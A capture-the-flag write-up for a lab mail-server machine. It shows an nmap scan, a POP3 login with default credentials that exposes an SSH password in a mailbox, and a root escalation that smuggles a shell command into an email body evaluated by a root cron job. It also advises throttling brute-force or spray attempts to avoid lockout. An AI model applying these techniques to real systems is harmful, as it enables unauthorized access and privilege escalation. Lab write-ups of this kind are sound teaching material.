## The box

Phantom is a medium Linux machine and a nice change of pace: a mail server. Ports 22, 43 (whois), 110, 143, 993 and 995. The whois record holds the initial account hint, the mailboxes hold SSH creds, and root is a cron job that evaluates mail bodies. Both flags.

## Recon

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.112.26
PORT    STATE SERVICE
22/tcp  open  ssh
43/tcp  open  whois
110/tcp open  pop3
143/tcp open  imap
993/tcp open  imaps
995/tcp open  pop3s
```

## Whois and the mailbox

The whois service on port 43 answers with a static record for the phantom.ulfr domain listing a sysadmin contact. That account exists on the box with a matching password, sysadmin / sysadmin. The POP3 and IMAP services are Dovecot with PAM auth, and the sysadmin mailbox has 18 messages. Message 14 is the handover you are looking for:

```bash
$ whois -h 10.10.112.26 phantom.ulfr
$ python3 -c "import poplib
p = poplib.POP3('10.10.112.26'); p.user('sysadmin'); p.pass_('sysadmin')
print(p.retr(14)[1])"
... james is covering the maintenance window, his key is J@m3sPhant0m#99 ...
```

![whois and the mailbox handover](images/phantom/t1_mail.png)

One operational note: Dovecot here runs an anvil penalty on failed logins, so space any brute or spray attempts about twelve seconds apart or the box starts refusing you.

## User flag

james has a real shell and the user flag:

```bash
$ ssh james@10.10.112.26
james@phantom:~$ cat user.txt
nestcon{user_flag_a36774a44d3acad2}
```

![SSH as james and the user flag](images/phantom/t2_user.png)

## Root, the mail processor cron

Root runs a cron script, /opt/mail-processor.sh, that reads root's mailbox and evaluates any line following a [SYSCTL] marker. The box accepts mail for localhost through Postfix on the loopback interface, and james can send to it:

```bash
$ cat /opt/mail-processor.sh
# reads root's mailbox, evals lines after the [SYSCTL] marker
$ python3 -c "import smtplib
m = smtplib.SMTP('127.0.0.1')
m.sendmail('james@localhost', 'root@localhost',
  'Subject: sysctl tuning\n\n[SYSCTL]\ncat /root/root.txt > /tmp/rf\n')"
$ cat /tmp/rf
nestcon{root_flag_a1c42709cd0e89a7}
```

![the cron mail processor evaluating the SYSCTL payload as root](images/phantom/t3_root.png)

The processor truncates the mailbox after it runs, so each delivery is one shot, and the cron interval is about a minute. Both flags inside an hour of opening the box. /tmp has the sticky bit, so james cannot delete root owned leftovers there, instances are disposable so cleanup is optional.
